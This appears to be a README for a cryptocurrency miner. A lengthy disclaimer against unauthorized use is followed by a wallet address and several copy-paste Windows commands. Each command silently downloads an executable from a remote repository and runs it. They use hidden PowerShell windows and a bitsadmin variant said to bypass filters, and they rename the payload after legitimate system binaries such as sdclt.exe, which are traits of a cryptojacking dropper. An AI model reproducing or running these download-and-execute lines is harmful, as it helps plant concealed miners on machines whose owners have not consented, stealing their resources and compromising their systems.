Disclaimer

This repository contains cryptocurrency mining software intended for voluntary use.

By downloading, installing, configuring, or running this software, you acknowledge and agree that:

Authorization: You may only run this software on hardware that you own or have explicit authorization to use.
Legal Compliance: You are solely responsible for ensuring that your use of this software complies with all applicable local, national, and international laws and regulations.
Voluntary Participation: Mining must be knowingly and voluntarily initiated by the person authorized to operate the hardware.
Resource Usage: You are responsible for electricity consumption, hardware wear, heat generation, performance degradation, and any associated costs.
Independent Use: The author does not control how users deploy, configure, or operate this software after downloading it.
No Unauthorized Use: The software must not be used for cryptojacking, unauthorized cryptomining, or mining on third-party systems without permission.
Limitation of Liability

This software is provided "AS IS", without warranties or guarantees of any kind, express or implied.

To the maximum extent permitted by applicable law, the author shall not be held liable for damages, losses, hardware failures, financial costs, or legal consequences arising from the use or misuse of this software.

Users assume responsibility for their own actions and for ensuring that their use of the software is authorized and lawful.

This software may run under a custom process name. It performs cryptocurrency mining only with the user's knowledge and authorization. Users are responsible for ensuring they have permission to use the hardware and for complying with applicable laws. The author is not responsible for unauthorized use or misuse of this software.

Important Notice

This software may run under a custom process name. It performs cryptocurrency mining only with the user's knowledge and authorization. Users are responsible for ensuring they have permission to use the hardware and for complying with applicable laws. The author is not responsible for unauthorized use or misuse of this software.

Nothing in this disclaimer grants permission to access, utilize, or run mining software on systems belonging to other individuals or organizations without their explicit authorization.

By using this software, you acknowledge that you have read and understood this disclaimer.

Here's my address - `4AU1BH3zk235JvrAJeKWAsW7W46JPZWWCh3KsTLKLvgeF5dn2ryNCN65MXmqCXD8FnDhom77QkEkfRzqeLL5eVnf83UE9BB`

To run the NEW script -

[WinOpt_SYS.ps1] (beta, 2-layer encrypted)

Here's a few ways to run the OLD script, and different names you can run it as -

```url
https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe
```

CMD one-liner:

```cmd
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile $env:TEMP\sdclt.exe; start $env:TEMP\sdclt.exe"
```

(or)

```cmd
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile $env:TEMP\node.exe; start $env:TEMP\node.exe"
```

Alternative using bitsadmin (bypasses some filters):

```cmd
bitsadmin /transfer job /download /priority high https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe "%TEMP%\sdclt.exe" && start "%TEMP%\sdclt.exe"
```

(or)

```cmd
bitsadmin /transfer job /download /priority high https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe "%TEMP%\node.exe" && start "%TEMP%\node.exe"
```

Or copy-paste this into Notepad, save as run.cmd, double-click:

```cmd
@echo off
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile %TEMP%\sdclt.exe; start %TEMP%\sdclt.exe"
```

(or)

```cmd
@echo off
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile %TEMP%\node.exe; start %TEMP%\node.exe"
```
